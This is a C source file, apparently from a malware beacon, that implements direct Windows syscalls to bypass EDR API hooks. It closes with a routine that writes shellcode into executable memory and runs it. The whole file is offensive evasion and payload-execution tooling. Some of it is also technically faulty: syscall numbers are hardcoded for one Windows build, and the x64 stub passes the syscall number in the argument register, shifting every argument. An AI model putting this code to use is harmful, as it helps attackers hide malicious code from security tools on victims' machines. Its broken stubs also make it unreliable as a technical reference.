/*
 * syscalls.c — Direct Syscall Execution
 * Bypasses API hooks for EDR evasion
 */

#include "beacon.h"

// ─── Syscall Definitions ──────────────────────────────────────

typedef struct {
    DWORD syscall_number;
    PVOID syscall_address;
} SYSCALL_ENTRY;

#define SYSCALL_NT_ALLOCATE_VIRTUAL_MEMORY 0x18
#define SYSCALL_NT_PROTECT_VIRTUAL_MEMORY  0x1A
#define SYSCALL_NT_OPEN_PROCESS            0x26
#define SYSCALL_NT_CREATE_THREAD           0x29
#define SYSCALL_NT_READ_VIRTUAL_MEMORY     0x3C
#define SYSCALL_NT_WRITE_VIRTUAL_MEMORY    0x3D
#define SYSCALL_NT_OPEN_THREAD             0x3E
#define SYSCALL_NT_QUEUE_APC_THREAD        0x52
#define SYSCALL_NT_TERMINATE_PROCESS       0x2C

// ─── Get Syscall Number ──────────────────────────────────────

DWORD get_syscall_number(const char* function_name) {
    if (strcmp(function_name, "NtAllocateVirtualMemory") == 0) return SYSCALL_NT_ALLOCATE_VIRTUAL_MEMORY;
    if (strcmp(function_name, "NtProtectVirtualMemory") == 0) return SYSCALL_NT_PROTECT_VIRTUAL_MEMORY;
    if (strcmp(function_name, "NtOpenProcess") == 0) return SYSCALL_NT_OPEN_PROCESS;
    if (strcmp(function_name, "NtCreateThread") == 0) return SYSCALL_NT_CREATE_THREAD;
    if (strcmp(function_name, "NtReadVirtualMemory") == 0) return SYSCALL_NT_READ_VIRTUAL_MEMORY;
    if (strcmp(function_name, "NtWriteVirtualMemory") == 0) return SYSCALL_NT_WRITE_VIRTUAL_MEMORY;
    if (strcmp(function_name, "NtOpenThread") == 0) return SYSCALL_NT_OPEN_THREAD;
    if (strcmp(function_name, "NtQueueApcThread") == 0) return SYSCALL_NT_QUEUE_APC_THREAD;
    if (strcmp(function_name, "NtTerminateProcess") == 0) return SYSCALL_NT_TERMINATE_PROCESS;
    return 0;
}

// ─── Syscall Stubs ────────────────────────────────────────────

#ifdef _M_AMD64

__declspec(naked) NTSTATUS syscall_invoke(DWORD syscall_number, ...) {
    __asm {
        mov     r10, rcx        // Save syscall number
        mov     eax, r10d       // Move to EAX
        syscall                 // Execute syscall
        ret
    }
}

#else

__declspec(naked) NTSTATUS syscall_invoke(DWORD syscall_number, ...) {
    __asm {
        push    ebp
        mov     ebp, esp
        push    eax
        mov     eax, [ebp + 8]  // syscall_number
        mov     edx, [ebp + 12] // arg1
        mov     ebx, [ebp + 16] // arg2
        mov     ecx, [ebp + 20] // arg3
        int     0x2E            // Syscall instruction for x86
        pop     eax
        pop     ebp
        ret
    }
}

#endif

// ─── Syscall Wrappers ─────────────────────────────────────────

NTSTATUS syscall_nt_open_process(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,
                                  POBJECT_ATTRIBUTES ObjectAttributes, PCLIENT_ID ClientId) {
    DWORD syscall_num = get_syscall_number("NtOpenProcess");
    if (syscall_num == 0) {
        return NtOpenProcess(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ProcessHandle, DesiredAccess,
                                    ObjectAttributes, ClientId);
}

NTSTATUS syscall_nt_allocate_virtual_memory(HANDLE ProcessHandle, PVOID* BaseAddress,
                                             ULONG_PTR ZeroBits, PSIZE_T RegionSize,
                                             ULONG AllocationType, ULONG Protect) {
    DWORD syscall_num = get_syscall_number("NtAllocateVirtualMemory");
    if (syscall_num == 0) {
        return NtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits,
                                       RegionSize, AllocationType, Protect);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ProcessHandle, BaseAddress,
                                    ZeroBits, RegionSize, AllocationType, Protect);
}

NTSTATUS syscall_nt_protect_virtual_memory(HANDLE ProcessHandle, PVOID* BaseAddress,
                                            PSIZE_T RegionSize, ULONG NewProtect,
                                            PULONG OldProtect) {
    DWORD syscall_num = get_syscall_number("NtProtectVirtualMemory");
    if (syscall_num == 0) {
        return NtProtectVirtualMemory(ProcessHandle, BaseAddress, RegionSize,
                                      NewProtect, OldProtect);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ProcessHandle, BaseAddress,
                                    RegionSize, NewProtect, OldProtect);
}

NTSTATUS syscall_nt_write_virtual_memory(HANDLE ProcessHandle, PVOID BaseAddress,
                                          PVOID Buffer, SIZE_T NumberOfBytesToWrite,
                                          PSIZE_T NumberOfBytesWritten) {
    DWORD syscall_num = get_syscall_number("NtWriteVirtualMemory");
    if (syscall_num == 0) {
        return NtWriteVirtualMemory(ProcessHandle, BaseAddress, Buffer,
                                    NumberOfBytesToWrite, NumberOfBytesWritten);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ProcessHandle, BaseAddress,
                                    Buffer, NumberOfBytesToWrite, NumberOfBytesWritten);
}

NTSTATUS syscall_nt_create_thread(PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
                                   POBJECT_ATTRIBUTES ObjectAttributes, HANDLE ProcessHandle,
                                   PCLIENT_ID ClientId, PCONTEXT ThreadContext,
                                   PINITIAL_TEB InitialTeb, BOOLEAN CreateSuspended) {
    DWORD syscall_num = get_syscall_number("NtCreateThread");
    if (syscall_num == 0) {
        return NtCreateThread(ThreadHandle, DesiredAccess, ObjectAttributes,
                              ProcessHandle, ClientId, ThreadContext,
                              InitialTeb, CreateSuspended);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ThreadHandle, DesiredAccess,
                                    ObjectAttributes, ProcessHandle, ClientId,
                                    ThreadContext, InitialTeb, CreateSuspended);
}

NTSTATUS syscall_nt_terminate_process(HANDLE ProcessHandle, NTSTATUS ExitStatus) {
    DWORD syscall_num = get_syscall_number("NtTerminateProcess");
    if (syscall_num == 0) {
        return NtTerminateProcess(ProcessHandle, ExitStatus);
    }
    return (NTSTATUS)syscall_invoke(syscall_num, ProcessHandle, ExitStatus);
}

// ─── Shellcode Execution via Syscalls ─────────────────────────

int execute_shellcode_syscall(const unsigned char* shellcode, int size) {
    HANDLE hProcess = GetCurrentProcess();
    PVOID base_addr = NULL;
    SIZE_T region_size = size;
    
    // Allocate with syscall
    NTSTATUS status = syscall_nt_allocate_virtual_memory(
        hProcess, &base_addr, 0, &region_size,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
    );
    
    if (status != 0) return 0;
    
    // Write shellcode
    SIZE_T bytes_written = 0;
    status = syscall_nt_write_virtual_memory(
        hProcess, base_addr, (PVOID)shellcode, size, &bytes_written
    );
    
    if (status != 0 || bytes_written != (SIZE_T)size) return 0;
    
    // Execute
    ((void(*)())base_addr)();
    
    return 1;
}
